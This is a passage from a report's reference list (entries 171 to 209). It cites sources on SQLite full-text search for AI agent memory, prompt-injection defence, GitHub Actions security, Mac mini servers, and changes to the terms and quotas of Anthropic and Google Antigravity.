https://dev.to/fex
_
beck
_
27bfd4dccd05f062/why-sqlitefts5-beats-vector-dbs-for-
ai-agent-memory-4inj
171. memweave: Zero-Infra AI Agent Memory with Markdown and SQLite,
https://towardsdatascience.com/memweave-zero-infra-ai-agent-memory-with-
markdown-and-sqlite-no-vector-database-required/
172. SQLite FTS5 replaced my vector search, and the engine was the,
https://slowbench.com/blog/retrieval/sqlite-fts5-replaced-vector-search
173. Hybrid Search Using sqlite-vec, FTS5, and Reciprocal Rank Fusion,
https://joinloop.co.in/blog/local-first-rag-sqlite-vec-fts5-hybrid-search
174. Prompt Injection Defense 2026: The Lethal Trifecta Test,
https://www.alekseialeinikov.com/en/blog/topics/security/prompt-injection-defen
se-2026-lethal-trifecta-test
175. The lethal trifecta for AI agents: private data, untrusted content, and,
https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/
176. Fine-grained PAT with "read-only" Issues permissions can ...
- GitHub,
https://github.com/orgs/community/discussions/180063
177. Design Patterns for Securing LLM Agents against Prompt Injections,
https://simonwillison.net/2025/Jun/13/prompt-injection-design-patterns/
178. Can CaMeLs Talk? Securing Multi-Agent Systems Against Indirect,
https://arxiv.org/html/2610.05640v1
179. Beltdown: Escaping the Claude Code sandbox — Accomplish Blog,
https://accomplish.ai/blog/beltdown-escaping-the-claude-code-sandbox/
180. Defeating Malicious Launch Persistence - 4n7m4n - Medium,
https://antman1p-30185.medium.com/defeating-malicious-launch-persistence-15
6e2b40fc67
181. Claude Code Subscription Split — June 15, 2026 - GitHub Gist,
https://gist.github.com/yurukusa/7d854616809e673ca8d23353ed8267a6
182. GitHub Actions 2026: what the new security roadmap really changes,
https://www.stephane-robert.info/en/post/github-actions-2026-security-roadma
p/
183. GitHub Actions blocks pull
_
request
_
target from 2 December,
https://jedkirby.com/blog/github-actions-pull-request-target-blocked-by-default
184. A Multi-Source Benchmark for Evaluating Structured Output Quality,
https://arxiv.org/html/2604.25359v1
185. Set up a Mac mini as an always-on home server - HomeTechOps,
https://hometechops.com/mac/mac-mini-home-server-setup
186. Just traded up to a new M6 Mac mini, and it asks if I want FileVault,
https://www.reddit.com/r/mac/comments/1x4b2uc/just
_
traded
_
up_
to
_
a
_
new
_
m6
_
mac
_
mini
_
and
_
it
_
asks/

=== page 42 ===
187. Best Practices for Configuring Your macOS Server - Help Center,
https://portal.greenmini.host/help/best-practices-for-configuring-your-macos-se
rver
188. Claude ToS: the Terms of Service in plain English (2026) - Autonomee,
https://autonomee.ai/blog/claude-code-terms-of-service-explained/
189. Anthropic updated terms and conditions on using subscription with,
https://www.reddit.com/r/ClaudeAI/comments/1sc1620/anthropic
_
updated
_
terms
_
and
_
conditions
_
on
_
using/
190. Anthropic pauses Claude Agent SDK subscription change on day it,
https://thenewstack.io/anthropic-pauses-claude-agent-sdk-subscription-change
/
191. Anthropic Pauses Its Claude Agent SDK Billing Change,
https://origami.sa/en/blog/anthropic-pauses-agent-sdk-subscription-billing-chan
ge/
192. Claude Setup Token: What It's For and Where It's Blocked - BetterClaw,
https://www.betterclaw.io/blog/claude-setup-token-third-party-tools
193. Legal and compliance - Claude Code Docs,
https://code.claude.com/docs/en/legal-and-compliance
194. Anthropic Usage Policy 2026: Nov 12 Rules and Abuse Ban - CellCog,
https://cellcog.ai/blog/anthropic-usage-policy-2026/
195. Anthropic Usage Policy 2026: Claude Abuse Ban, Nov 12 - explainx.ai,
https://explainx.ai/blog/anthropic-2026-usage-policy-abusive-behavior-toward-cl
aude-ban-weapons-surveillance-2026
196. Google updates Antigravity terms and adds DeepMind science tools,
https://www.gptunnel.ru/en/blog/google-antigravity-science-and-terms
197. Google limits Antigravity bans to the coding tool, spells out banned agent
setups,
https://www.infoworld.com/article/4255695/google-limits-antigravity-bans-to-the
-coding-tool-spells-out-banned-agent-setups.html
198. Is Google Antigravity Safe? New Terms on Account Bans - explainx.ai,
https://explainx.ai/blog/google-antigravity-terms-suspension-wont-ban-google-a
ccount-december-2026
199. Google Antigravity terms update: what developers can do - NeoTeo,
https://www.neoteo.com/en/google-antigravity-terms-update-what-developers-
can-do
200. appeal submitted 3 December 2026 - Google Antigravity,
https://discuss.ai.google.dev/t/formal-consumer-complaint-google-ai-ultra-antig
ravity-suspension-appeal-submitted-3-december-2026/210032
201. Did Antigravity Pro weekly quota shrink (~40%) after the Dec 1 reset?,
https://discuss.ai.google.dev/t/did-antigravity-pro-weekly-quota-shrink-40-after-
the-dec-1-reset/209085
202. Google says Antigravity has 5 million weekly users and resets Gemini quotas,
https://startupfortune.com/google-says-antigravity-has-5-million-weekly-users-a
nd-resets-gemini-quotas/
203. antigravity-subscription-directsdk | Hermes Marketplace,

=== page 43 ===
https://hermes-agent.nousresearch.com/marketplace/antigravity-subscription-dir
ectsdk
204. Claude Agent SDK Billing Change (June 2026) + Claude 4 Retirement,
https://usagebox.com/articles/anthropic-june-15-agent-sdk-credit-split-claude-4
-retirement
205. OWASP LLM Top 10 2026: What Each Risk Means for Your Data,
https://www.forcepoint.com/blog/insights/owasp-llm-top-10
206. Mac Mini as a Server: Complete 2026 Setup Guide,
https://nordicsilicon.io/blog/mac-mini-as-a-server
207. Google AI Pro and Ultra include $10 to $100 a month for the Gemini,
https://enjoy.dev/blog/google-ai-pro-ultra-api-credits/
208. Google resets Antigravity usage quotas for all users,...
- daily.dev,
https://daily.dev/posts/google-resets-antigravity-usage-quotas-for-all-users-with
-caching-changes-promising-about-22-more--gpetqlpvd
209. AgentMeterNas - Gitea: Git with a cup of tea - Synology.me,
http://leesanghyo.synology.me:8418/AI
_
Dev/AgentMeterNas/compare/58c41d041
dd6af4830afadc552027d557e375373...v0.1.9